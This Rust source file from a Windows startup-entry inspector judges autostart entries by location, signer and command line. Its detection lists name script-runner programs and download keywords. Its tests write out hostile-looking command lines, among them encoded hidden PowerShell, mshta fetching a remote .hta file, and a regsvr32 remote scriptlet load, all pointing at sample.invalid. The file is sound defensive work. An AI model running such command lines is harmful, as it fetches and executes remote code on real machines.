//! What else starts by itself, in the places that Task Manager does not show: sign-in, tasks, services, add-ons and more.
//! Everything found is judged in plain words. Nothing here says "virus", because a list of places cannot know that.

use crate::startup::program;

/// Where something can start by itself.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum Spot {
    /// The programs Windows opens for signing in.
    SignIn,
    /// A script that runs at every sign-in.
    Script,
    /// Another program is opened in place of the wanted one.
    Instead,
    /// Loaded into every program with a window.
    Inside,
    /// Runs before Windows is there.
    Early,
    /// Reads or checks the password while signing in.
    Login,
    /// Waits for an event inside Windows.
    Event,
    /// Runs with every command window.
    Prompt,
    /// Set by an organisation, or by something that pretends to be one.
    Policy,
    /// A browser add-on that somebody else put there.
    Browser,
    /// Runs one more time at the next sign-in, usually to finish an installation.
    Once,
    /// The screen saver is a program too.
    Saver,
    /// Runs once for each new person on this laptop.
    FirstTime,
    /// Parts of the right click menu and marks on the pictures of files.
    Explorer,
    Printer,
    Service,
    Driver,
    Run,
    Task,
}

impl Spot {
    pub const ALL: [Spot; 19] = [
        Spot::SignIn,
        Spot::Script,
        Spot::Instead,
        Spot::Inside,
        Spot::Early,
        Spot::Login,
        Spot::Event,
        Spot::Prompt,
        Spot::Policy,
        Spot::Browser,
        Spot::Once,
        Spot::Saver,
        Spot::FirstTime,
        Spot::Explorer,
        Spot::Printer,
        Spot::Service,
        Spot::Driver,
        Spot::Run,
        Spot::Task,
    ];

    pub fn word(self) -> &'static str {
        match self {
            Spot::SignIn => "signin",
            Spot::Script => "script",
            Spot::Instead => "instead",
            Spot::Inside => "inside",
            Spot::Early => "early",
            Spot::Login => "login",
            Spot::Event => "event",
            Spot::Prompt => "prompt",
            Spot::Policy => "policy",
            Spot::Browser => "browser",
            Spot::Once => "once",
            Spot::Saver => "saver",
            Spot::FirstTime => "firsttime",
            Spot::Explorer => "explorer",
            Spot::Printer => "printer",
            Spot::Service => "service",
            Spot::Driver => "driver",
            Spot::Run => "run",
            Spot::Task => "task",
        }
    }

    /// The name of the place, and what happens there.
    pub fn told(self) -> (&'static str, &'static str) {
        match self {
            Spot::SignIn => ("Sign-in", "Opened by Windows itself when you sign in"),
            Spot::Script => ("Sign-in script", "Runs at every sign-in"),
            Spot::Instead => (
                "In place of a program",
                "Opened when you open another program",
            ),
            Spot::Inside => (
                "Inside every program",
                "Loaded into each program with a window",
            ),
            Spot::Early => ("Before Windows", "Runs before Windows is ready"),
            Spot::Login => ("Password check", "Takes part when you sign in"),
            Spot::Event => (
                "Waiting for an event",
                "Runs when something happens in Windows",
            ),
            Spot::Prompt => ("Command window", "Runs with every command window"),
            Spot::Policy => ("Set by an organisation", "Runs at every sign-in"),
            Spot::Browser => ("Browser add-on", "Put into the browser from outside"),
            Spot::Once => (
                "One more time",
                "Runs once at the next sign-in, usually to finish an installation",
            ),
            Spot::Saver => ("Screen saver", "Runs when nobody uses the laptop"),
            Spot::FirstTime => (
                "First sign-in",
                "Runs once for every new person on this laptop",
            ),
            Spot::Explorer => (
                "Right click menu",
                "Loaded by the Explorer with the menu and the marks on files",
            ),
            Spot::Printer => ("Printing", "Loaded by the printing service"),
            Spot::Service => ("Services", "Start with the laptop, without a window"),
            Spot::Driver => ("Drivers", "Make the parts of the laptop work"),
            Spot::Run => ("Startup apps", "In the list above"),
            Spot::Task => ("Planned tasks", "Start at sign-in or with the laptop"),
        }
    }

    /// Hardly any honest program needs these. What is found there is told, even if nothing else is odd about it.
    fn rare(self) -> bool {
        matches!(
            self,
            Spot::SignIn
                | Spot::Script
                | Spot::Instead
                | Spot::Inside
                | Spot::Early
                | Spot::Login
                | Spot::Event
                | Spot::Prompt
                | Spot::Policy
        )
    }
}

#[derive(Clone, Debug, PartialEq)]
pub struct Found {
    pub spot: Spot,
    /// The name of the entry in Windows, which is not always one for people.
    pub id: String,
    pub name: String,
    /// What is written there, word for word.
    pub line: String,
    /// The whole path of its file. Empty if there is none.
    pub file: String,
    pub maker: String,
    /// Whether the file carries a valid signature. None if that was not asked, or cannot be answered for this kind.
    pub proven: Option<bool>,
    pub missing: bool,
    /// For entries that belong to this person alone: where it is written. Only these can be switched off here.
    pub own: Option<String>,
    pub on: bool,
}

impl Found {
    /// Stays the same when a program is updated, so that an update does not look like something new.
    pub fn key(&self) -> String {
        let mut key = format!("{}|{}", self.spot.word(), steady(&self.id));
        if self.spot.rare() {
            key += "|";
            key += &stem(&self.file);
        }
        key
    }
}

/// A name without the numbers that change with every version: "Updater 132.0.6833.0" and "Updater {4F2A-01}" stay
/// "updater". A single number stays, because "Helper 2" is another one than "Helper 1".
fn steady(name: &str) -> String {
    let name = name.to_lowercase();
    // Everything up to the first number that a program made up for itself.
    let name = name.split('{').next().unwrap_or_default();
    let mut out = String::new();
    let mut number = String::new();
    for c in name.chars().chain(['|']) {
        if c.is_ascii_digit() || c == '.' {
            number.push(c);
            continue;
        }
        if number.len() < 4 {
            out += &number;
        }
        number.clear();
        if c != '|' {
            out.push(c);
        }
    }
    out.trim().to_string()
}

/// Folders of this laptop, in small letters and without a stroke at the end.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Folders {
    pub windows: String,
    pub temporary: String,
    pub downloads: String,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    /// As it should be.
    Usual,
    /// Its program is gone. It does nothing.
    Leftover,
    Look,
    Odd,
}

#[derive(Clone, Debug, PartialEq)]
pub struct Judged {
    pub level: Level,
    pub why: String,
}

/// "C:\a\Tool.exe" is "tool".
fn stem(file: &str) -> String {
    let name = file.rsplit('\\').next().unwrap_or(file).to_lowercase();
    name.rsplit_once('.')
        .map_or(name.clone(), |(stem, _)| stem.to_string())
}

fn inside(file: &str, folder: &str) -> bool {
    !folder.is_empty()
        && file
            .strip_prefix(folder)
            .is_some_and(|rest| rest.starts_with('\\'))
}

/// Belongs to Windows: its file lies in the folder of Windows, where only an administrator can write, and Microsoft
/// is written in it.
fn of_windows(one: &Found, file: &str, folders: &Folders) -> bool {
    inside(file, &folders.windows) && one.maker.to_lowercase().contains("microsoft")
}

/// Parts of Windows that other programs like to be mistaken for.
const TWINS: [&str; 12] = [
    "svchost",
    "lsass",
    "csrss",
    "services",
    "winlogon",
    "explorer",
    "smss",
    "wininit",
    "spoolsv",
    "taskhostw",
    "runtimebroker",
    "conhost",
];

/// Programs of Windows that run whatever is written behind them.
const RUNNERS: [&str; 9] = [
    "powershell",
    "pwsh",
    "cmd",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "bitsadmin",
];

/// Whether the line hides what it does, or fetches it from the internet.
fn veiled(line: &str) -> bool {
    let line = line.to_lowercase();
    let first = line.split_whitespace().next().unwrap_or_default();
    let runs = RUNNERS.contains(&stem(first).as_str())
        || RUNNERS.contains(&stem(program(&line)).as_str())
        || RUNNERS.iter().any(|r| line.contains(&format!("{r}.exe")));
    let shell = line.contains("powershell") || line.contains("pwsh");
    let coded = line.split_whitespace().any(|w| {
        let w = w.replace('/', "-");
        // PowerShell takes every beginning of this word that is long enough.
        w == "-e" || (w.len() > 2 && "-encodedcommand".starts_with(w.as_str())) || w == "-ec"
    });
    let from_afar = [
        "http://",
        "https://",
        "downloadstring",
        "downloadfile",
        "frombase64",
        "javascript:",
        "vbscript:",
        "invoke-expression",
        "scrobj",
    ];
    runs && ((coded && shell) || from_afar.iter().any(|w| line.contains(w)))
}

pub fn judge(one: &Found, folders: &Folders) -> Judged {
    let file = one.file.to_lowercase();
    let made = |level, why: &str| Judged {
        level,
        why: why.into(),
    };
    if veiled(&one.line) {
        return made(
            Level::Odd,
            "It hides what it does, or fetches something from the internet when it starts.",
        );
    }
    if !file.is_empty() && !inside(&file, &folders.windows) {
        if TWINS.contains(&stem(&file).as_str()) {
            return made(
                Level::Odd,
                "It is called like a part of Windows, but it lies in another folder.",
            );
        }
        let strange = inside(&file, &folders.temporary)
            || inside(&file, &folders.downloads)
            || file.contains(r"\users\public\")
            || file.contains(r"\$recycle.bin\");
        if strange && !one.missing {
            return made(
                Level::Odd,
                "It starts from a folder for temporary or downloaded files. Installed programs do not live there.",
            );
        }
    }
    if one.spot == Spot::Instead {
        return made(
            Level::Look,
            if one.missing {
                "This opens in place of the program you want, and it is gone. So that program cannot open at all."
            } else {
                "This opens in place of the program you want. Some tools do that on purpose, for example another Task Manager."
            },
        );
    }
    if one.missing {
        return made(
            Level::Leftover,
            "Its program is not there any more, so nothing starts.",
        );
    }
    if of_windows(one, &file, folders) {
        return made(Level::Usual, "");
    }
    if one.spot == Spot::Browser {
        return made(
            Level::Look,
            "The browser does not let you remove it. A school or a company may want that. On your own laptop it is unusual.",
        );
    }
    if one.spot.rare() {
        return made(
            Level::Look,
            "Few programs use this place. If you do not know the name, find out what it belongs to.",
        );
    }
    if one.proven == Some(false) && one.maker.is_empty() {
        return made(
            Level::Look,
            "The file does not say who made it, and nobody vouches for it.",
        );
    }
    made(Level::Usual, "")
}

/// Whether the value of a well-known entry is the one Windows came with.
pub fn as_delivered(name: &str, value: &str, folders: &Folders) -> bool {
    let value = value.trim().to_lowercase();
    let own = |file: &str, part: &str| {
        let file = file.trim().trim_matches('"');
        file == part
            || file == format!(r"{}\{part}", folders.windows)
            || file == format!(r"{}\system32\{part}", folders.windows)
    };
    match name.to_lowercase().as_str() {
        "shell" => own(&value, "explorer.exe"),
        "userinit" => {
            let mut parts = value.split(',').filter(|p| !p.trim().is_empty()).peekable();
            parts.peek().is_some() && parts.all(|p| own(p, "userinit.exe"))
        }
        // The check of the drive at the start, in all its forms.
        "bootexecute" => value.starts_with("autocheck autochk"),
        _ => value.is_empty(),
    }
}

/// The whole path of a driver or service, from the shortened forms that Windows allows there.
pub fn full_path(line: &str, windows: &str) -> String {
    let line = line.trim().trim_start_matches(r"\??\");
    let quoted = line.starts_with('"');
    let lower = line.to_ascii_lowercase();
    let file = if quoted {
        program(line)
    } else {
        let end = [".sys", ".exe", ".dll"]
            .iter()
            .filter_map(|e| {
                lower
                    .match_indices(e)
                    .map(|(at, _)| at + 4)
                    .find(|at| lower[*at..].is_empty() || lower[*at..].starts_with(' '))
            })
            .min();
        end.and_then(|at| line.get(..at)).unwrap_or(line)
    };
    let lower = file.to_ascii_lowercase();
    for start in [r"\systemroot\", r"%systemroot%\", r"%windir%\"] {
        if lower.starts_with(start) {
            return format!(r"{windows}\{}", &file[start.len()..]);
        }
    }
    if lower.starts_with(r"system32\") {
        return format!(r"{windows}\{file}");
    }
    file.to_string()
}

/// Everything of one place that is as it should be, in one line.
#[derive(Clone, Debug, PartialEq)]
pub struct Heap {
    pub spot: Spot,
    pub count: usize,
    pub names: String,
}

const NAMED: usize = 6;

/// The entries of other makers without anything odd, by place.
pub fn heaps(list: &[Found], folders: &Folders) -> Vec<Heap> {
    Spot::ALL
        .into_iter()
        // These two are in the lists above, line by line.
        .filter(|spot| !matches!(spot, Spot::Run | Spot::Task))
        .filter_map(|spot| {
            let mut names: Vec<&str> = { list.iter() }
                .filter(|f| f.spot == spot && f.on)
                .filter(|f| !of_windows(f, &f.file.to_lowercase(), folders))
                .filter(|f| judge(f, folders).level == Level::Usual)
                .map(|f| f.name.as_str())
                .collect();
            names.sort_by_key(|n| n.to_lowercase());
            names.dedup();
            let count = names.len();
            let more = count.saturating_sub(NAMED);
            let mut text = names[..count.min(NAMED)].join(", ");
            if more > 0 {
                text += &format!(" and {more} more");
            }
            (count > 0).then_some(Heap {
                spot,
                count,
                names: text,
            })
        })
        .collect()
}

/// The entries that are shown one by one: what is odd first, and what was switched off here.
pub fn shown<'a>(list: &'a [Found], folders: &Folders) -> Vec<(&'a Found, Judged)> {
    let mut rows: Vec<(&Found, Judged)> = { list.iter() }
        .map(|f| (f, judge(f, folders)))
        .filter(|(f, judged)| {
            // The list above says already that a startup app is gone.
            let twice = matches!(f.spot, Spot::Run | Spot::Task) && judged.level == Level::Leftover;
            !f.on || (judged.level > Level::Usual && !twice)
        })
        .collect();
    rows.sort_by(|(a, x), (b, y)| {
        (y.level.cmp(&x.level)).then_with(|| a.name.to_lowercase().cmp(&b.name.to_lowercase()))
    });
    rows
}

/// One sentence for the whole search.
pub fn summary(list: &[Found], folders: &Folders, blind: &[Spot]) -> String {
    let on: Vec<&Found> = list.iter().filter(|f| f.on).collect();
    let windows = { on.iter() }
        .filter(|f| of_windows(f, &f.file.to_lowercase(), folders))
        .count();
    let count = |level| {
        on.iter()
            .filter(|f| judge(f, folders).level == level)
            .count()
    };
    let (odd, look) = (count(Level::Odd), count(Level::Look));
    let things = |n: usize| {
        if n == 1 {
            "1 is".to_string()
        } else {
            format!("{n} are")
        }
    };
    let mut text = format!(
        "{} entries found, {windows} of them {} to Windows. ",
        on.len(),
        if windows == 1 { "belongs" } else { "belong" }
    );
    text += &match (odd, look) {
        (0, 0) => "Nothing looks odd.".to_string(),
        (0, look) => format!("Nothing looks odd, {} worth a look.", things(look)),
        (odd, 0) => format!("{} odd.", things(odd)),
        (odd, look) => format!("{} odd, {} worth a look.", things(odd), things(look)),
    };
    if !blind.is_empty() {
        let names: Vec<&str> = blind.iter().map(|s| s.told().0).collect();
        text += &format!(
            " Windows did not let Headroom look at: {}.",
            names.join(", ")
        );
    }
    text
}

/// What is remembered of a look: the entries of other makers. Windows changes its own with every update, and startup
/// apps and tasks are remembered with the list above.
pub fn keys(list: &[Found], folders: &Folders) -> Vec<String> {
    let mut keys: Vec<String> = { list.iter() }
        .filter(|f| f.on && !matches!(f.spot, Spot::Run | Spot::Task))
        .filter(|f| !of_windows(f, &f.file.to_lowercase(), folders))
        .map(Found::key)
        .collect();
    keys.sort();
    keys.dedup();
    keys.truncate(MOST);
    keys
}

/// What came since the last look, and what was gone and is there again.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Fresh {
    pub new: Vec<String>,
    pub back: Vec<String>,
}

/// More than any laptop has. A stop in case something goes wrong.
const MOST: usize = 4_000;

/// Whether this belongs to a place that could not be read.
fn unseen(key: &str, blind: &[Spot]) -> bool {
    blind.iter().any(|s| {
        key.strip_prefix(s.word())
            .is_some_and(|rest| rest.starts_with('|'))
    })
}

/// Compares with what was there before. `gone` remembers what disappeared, so that its return is noticed. Places that
/// could not be read this time say nothing about what is there.
pub fn compare(known: &[String], gone: &mut Vec<String>, now: &[String], blind: &[Spot]) -> Fresh {
    if known.is_empty() {
        // The first look only learns.
        return Fresh::default();
    }
    let mut fresh = Fresh::default();
    for key in now {
        if gone.contains(key) {
            fresh.back.push(key.clone());
        } else if !known.contains(key) {
            fresh.new.push(key.clone());
        }
    }
    for key in known {
        if !now.contains(key) && !gone.contains(key) && !unseen(key, blind) {
            gone.push(key.clone());
        }
    }
    gone.truncate(MOST);
    fresh
}

/// After the person has seen the list: all of it is known, and what is there is not gone.
pub fn learn(known: &mut Vec<String>, gone: &mut Vec<String>, now: &[String], blind: &[Spot]) {
    // Looks once more, so that nothing that vanished is forgotten.
    let _ = compare(known, gone, now, blind);
    let mut now = now.to_vec();
    gone.retain(|key| !now.contains(key));
    now.extend(known.drain(..).filter(|key| unseen(key, blind)));
    now.sort();
    now.dedup();
    now.truncate(MOST);
    *known = now;
}

#[cfg(test)]
mod tests {
    use super::*;

    fn folders() -> Folders {
        Folders {
            windows: r"c:\windows".into(),
            temporary: r"c:\users\sample\appdata\local\temp".into(),
            downloads: r"c:\users\sample\downloads".into(),
        }
    }

    fn found(spot: Spot, name: &str, file: &str, maker: &str) -> Found {
        Found {
            spot,
            id: name.into(),
            name: name.into(),
            line: file.into(),
            file: file.into(),
            maker: maker.into(),
            proven: Some(true),
            missing: false,
            own: None,
            on: true,
        }
    }

    fn level(one: &Found) -> Level {
        judge(one, &folders()).level
    }

    #[test]
    fn honest_programs_are_left_in_peace() {
        for one in [
            found(
                Spot::Service,
                "Print",
                r"C:\Windows\System32\spoolsv.exe",
                "Microsoft Corporation",
            ),
            found(
                Spot::Service,
                "Sound",
                r"C:\Program Files\Sample\sound.exe",
                "Sample",
            ),
            found(
                Spot::Driver,
                "Touchpad",
                r"C:\Windows\System32\drivers\pad.sys",
                "Sample",
            ),
            found(
                Spot::Login,
                "msv1_0",
                r"C:\Windows\System32\msv1_0.dll",
                "Microsoft Corporation",
            ),
            Found {
                // Many small free programs carry no signature.
                proven: Some(false),
                ..found(
                    Spot::Explorer,
                    "Packer",
                    r"C:\Program Files\Packer\p.dll",
                    "One person",
                )
            },
        ] {
            assert_eq!(level(&one), Level::Usual, "{}", one.name);
        }
    }

    #[test]
    fn odd_things_are_told_with_the_reason() {
        let twin = found(
            Spot::Run,
            "Host",
            r"C:\Users\sample\AppData\Roaming\svchost.exe",
            "",
        );
        assert_eq!(level(&twin), Level::Odd);
        assert!(judge(&twin, &folders()).why.contains("another folder"));
        let loose = found(
            Spot::Task,
            "Update",
            r"C:\Users\sample\AppData\Local\Temp\u.exe",
            "Sample",
        );
        assert_eq!(level(&loose), Level::Odd);
        let mut nobody = found(Spot::Service, "x", r"C:\ProgramData\x\x.exe", "");
        nobody.proven = Some(false);
        assert_eq!(level(&nobody), Level::Look);
        // The same program of a maker is fine as a service, and worth a look where hardly anybody is.
        let maker = found(
            Spot::SignIn,
            "Shell",
            r"C:\Program Files\Sample\shell.exe",
            "Sample",
        );
        assert_eq!(level(&maker), Level::Look);
    }

    #[test]
    fn a_folder_with_a_similar_name_is_not_the_folder_of_windows() {
        let one = found(
            Spot::Service,
            "x",
            r"C:\Windows2\svchost.exe",
            "Microsoft Corporation",
        );
        assert_eq!(level(&one), Level::Odd);
        let one = found(
            Spot::Service,
            "x",
            r"C:\Windows\SysWOW64\svchost.exe",
            "Microsoft Corporation",
        );
        assert_eq!(level(&one), Level::Usual);
    }

    #[test]
    fn hidden_commands_are_found_and_plain_ones_are_not() {
        for line in [
            r"powershell.exe -w hidden -enc SQBFAFgA",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -EncodedCommand SQBFAFgA",
            r"powershell -e SQBFAFgA",
            r"mshta.exe https://sample.invalid/a.hta",
            r"mshta javascript:close()",
            r"cmd.exe /c start /min powershell.exe iwr http://sample.invalid",
            r"regsvr32 /s /u /i:http://sample.invalid/x.sct scrobj.dll",
        ] {
            assert!(veiled(line), "{line}");
        }
        for line in [
            r"C:\Program Files\Sample\sample.exe --e --open https://sample.invalid",
            r"powershell.exe -File C:\tools\morning.ps1",
            r"powershell.exe -ExecutionPolicy Bypass -File C:\tools\morning.ps1",
            r"cmd.exe /c C:\tools\a.cmd",
            r"rundll32.exe shell32.dll,Control_RunDLL",
            r"explorer.exe",
            "",
        ] {
            assert!(!veiled(line), "{line}");
        }
    }

    #[test]
    fn a_program_that_cannot_open_is_explained() {
        let mut one = found(Spot::Instead, "taskmgr.exe", r"C:\Tools\other.exe", "Other");
        assert_eq!(level(&one), Level::Look);
        one.missing = true;
        assert!(judge(&one, &folders()).why.contains("cannot open"));
        let mut old = found(Spot::Service, "Old", r"C:\Program Files\Old\old.exe", "");
        old.missing = true;
        assert_eq!(level(&old), Level::Leftover);
    }

    #[test]
    fn the_values_windows_comes_with_are_known() {
        let f = folders();
        for (name, value) in [
            ("Shell", "explorer.exe"),
            ("Shell", r"C:\Windows\explorer.exe"),
            ("Userinit", r"C:\Windows\system32\userinit.exe,"),
            ("BootExecute", "autocheck autochk *"),
            ("AppInit_DLLs", ""),
        ] {
            assert!(as_delivered(name, value, &f), "{name} {value}");
        }
        for (name, value) in [
            ("Shell", r"explorer.exe, C:\x\y.exe"),
            ("Shell", r"C:\x\explorer.exe"),
            ("Shell", ""),
            ("Userinit", r"C:\Windows\system32\userinit.exe,C:\x\y.exe"),
            ("Userinit", ""),
            ("BootExecute", "cleaner"),
            ("AppInit_DLLs", r"C:\x\y.dll"),
        ] {
            assert!(!as_delivered(name, value, &f), "{name} {value}");
        }
    }

    #[test]
    fn short_paths_of_drivers_become_whole() {
        let w = r"C:\Windows";
        for (line, whole) in [
            (
                r"\SystemRoot\System32\drivers\a.sys",
                r"C:\Windows\System32\drivers\a.sys",
            ),
            (
                r"System32\drivers\a.sys",
                r"C:\Windows\System32\drivers\a.sys",
            ),
            (r"\??\C:\Program Files\A\a.sys", r"C:\Program Files\A\a.sys"),
            (
                r#""C:\Program Files\A\a.exe" -x"#,
                r"C:\Program Files\A\a.exe",
            ),
            (
                r"C:\Program Files\A b\a.exe -x y.exe",
                r"C:\Program Files\A b\a.exe",
            ),
            (
                r"%SystemRoot%\system32\svchost.exe -k x",
                r"C:\Windows\system32\svchost.exe",
            ),
            ("", ""),
        ] {
            assert_eq!(full_path(line, w), whole, "{line}");
        }
    }

    #[test]
    fn the_page_shows_odd_things_first_and_the_rest_in_heaps() {
        let mut list: Vec<Found> = (0..8)
            .map(|i| {
                found(
                    Spot::Service,
                    &format!("Service {i}"),
                    r"C:\Program Files\S\s.exe",
                    "Sample",
                )
            })
            .collect();
        list.push(found(
            Spot::Prompt,
            "AutoRun",
            r"C:\Tools\colours.exe",
            "Sample",
        ));
        list.push(found(Spot::Run, "Host", r"C:\Users\Public\svchost.exe", ""));
        list.push(found(
            Spot::Service,
            "Print",
            r"C:\Windows\System32\spoolsv.exe",
            "Microsoft Corporation",
        ));
        let rows = shown(&list, &folders());
        let names: Vec<&str> = rows.iter().map(|(f, _)| f.name.as_str()).collect();
        assert_eq!(names, ["Host", "AutoRun"]);
        let heaps = heaps(&list, &folders());
        assert_eq!(heaps.len(), 1);
        assert_eq!(heaps[0].count, 8);
        assert!(heaps[0].names.ends_with("Service 5 and 2 more"));
        assert_eq!(
            summary(&list, &folders(), &[]),
            "11 entries found, 1 of them belongs to Windows. 1 is odd, 1 is worth a look."
        );
        assert!(
            summary(&[], &folders(), &[Spot::Event]).ends_with("look at: Waiting for an event.")
        );
        // Switched off here: it stays in sight, so that it can be switched on again.
        list[8].on = false;
        assert_eq!(shown(&list, &folders()).len(), 2);
    }

    #[test]
    fn numbers_of_a_version_do_not_make_a_new_name() {
        for (a, b) in [
            ("Sample Updater 132.0.6833.0", "Sample Updater 133.1.1.2"),
            ("SampleUpdate{4F2A-01}", "sampleupdate{99BB-02}"),
        ] {
            assert_eq!(steady(a), steady(b));
        }
        assert_ne!(steady("Helper 1"), steady("Helper 2"));
        assert_eq!(steady("x64 Helper"), "x64 helper");
    }

    #[test]
    fn what_comes_and_what_comes_back_is_noticed() {
        let keys = |list: &[Found]| keys(list, &folders());
        let a = found(Spot::Service, "A 1.0.2", r"C:\a\1.0.2\a.exe", "Sample");
        let b = found(Spot::Service, "B", r"C:\b\b.exe", "Sample");
        let (mut known, mut gone) = (Vec::new(), Vec::new());
        let both = keys(&[a.clone(), b.clone()]);
        let first = compare(&known, &mut gone, &both, &[]);
        assert_eq!(first, Fresh::default(), "the first look only learns");
        learn(&mut known, &mut gone, &both, &[]);
        // An update gives it another number and another folder. That is not news.
        let newer = found(Spot::Service, "A 2.0.0", r"C:\a\2.0.0\a.exe", "Sample");
        let now = keys(&[newer, b.clone()]);
        assert_eq!(compare(&known, &mut gone, &now, &[]), Fresh::default());
        // B is removed, and after some restarts it is there again.
        let alone = keys(std::slice::from_ref(&a));
        assert_eq!(compare(&known, &mut gone, &alone, &[]), Fresh::default());
        learn(&mut known, &mut gone, &alone, &[]);
        let fresh = compare(&known, &mut gone, &both, &[]);
        assert_eq!((fresh.new.len(), fresh.back), (0, vec![b.key()]));
        learn(&mut known, &mut gone, &both, &[]);
        assert_eq!(compare(&known, &mut gone, &both, &[]), Fresh::default());
        let c = found(Spot::Driver, "C", r"C:\c\c.sys", "Sample");
        let fresh = compare(&known, &mut gone, &keys(&[a, b, c.clone()]), &[]);
        assert_eq!((fresh.new, fresh.back.len()), (vec![c.key()], 0));
    }

    #[test]
    fn only_other_makers_are_remembered() {
        let windows = r"C:\Windows\System32\spoolsv.exe";
        let list = [
            found(Spot::Service, "Print", windows, "Microsoft Corporation"),
            found(Spot::Run, "Music", r"C:\m\m.exe", "Sample"),
        ];
        assert!(keys(&list, &folders()).is_empty());
    }

    #[test]
    fn a_place_that_could_not_be_read_is_no_news() {
        let event = found(Spot::Event, "E", r"C:\e\e.exe", "Sample");
        let other = found(Spot::Service, "A", r"C:\a\a.exe", "Sample");
        let (mut known, mut gone) = (Vec::new(), Vec::new());
        let both = keys(&[event, other.clone()], &folders());
        learn(&mut known, &mut gone, &both, &[]);
        let alone = keys(&[other], &folders());
        let _ = compare(&known, &mut gone, &alone, &[Spot::Event]);
        assert!(gone.is_empty());
        assert_eq!(compare(&known, &mut gone, &both, &[]), Fresh::default());
    }
}
